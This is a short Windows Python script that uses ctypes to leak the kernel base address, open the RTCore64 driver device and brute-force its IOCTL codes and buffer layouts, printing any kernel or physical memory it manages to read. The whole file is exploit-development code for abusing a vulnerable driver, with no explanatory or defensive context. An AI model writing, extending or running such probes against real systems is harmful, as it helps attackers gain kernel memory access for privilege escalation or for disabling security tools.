import ctypes, ctypes.wintypes as wt, struct
k32 = ctypes.WinDLL("kernel32", use_last_error=True)
psapi = ctypes.WinDLL("psapi")
k32.CreateFileW.restype = wt.HANDLE
psapi.EnumDeviceDrivers.argtypes = [ctypes.c_void_p, wt.DWORD, ctypes.POINTER(wt.DWORD)]
arr = (ctypes.c_void_p * 512)(); need = wt.DWORD(0)
psapi.EnumDeviceDrivers(ctypes.byref(arr), ctypes.sizeof(arr), ctypes.byref(need))
kbase = arr[0]
print("kbase", hex(kbase))
h = k32.CreateFileW(r"\\.\RTCore64", 0xC0000000, 3, None, 3, 0, None)
print("dev", h)
def t(code, addr, aoff, insz, outsz):
    buf = (ctypes.c_ubyte * 0x1000)()
    struct.pack_into("<Q", buf, aoff, addr)
    out = wt.DWORD(0)
    ok = k32.DeviceIoControl(h, code, buf, insz, buf, outsz, ctypes.byref(out), None)
    return ok, ctypes.get_last_error(), bytes(buf[:0x80]).hex()
for name, addr in (("phys1000", 0x1000), ("kva", kbase)):
    for code in (0x80002004, 0x80002040, 0x8000204C):
        for aoff in (0, 8, 0x10, 0x18):
            for insz, outsz in ((0x18, 0x18), (0x20, 0x20), (0x30, 0x30), (0x30, 0x1000)):
                ok, err, d = t(code, addr, aoff, insz, outsz)
                if ok:
                    print("HIT", name, hex(code), "aoff", hex(aoff), "in", insz, "out", outsz)
                    print("    ", d)
                elif err not in (87,):
                    print("..", name, hex(code), "aoff", hex(aoff), "in", insz, "out", outsz, "err", err)
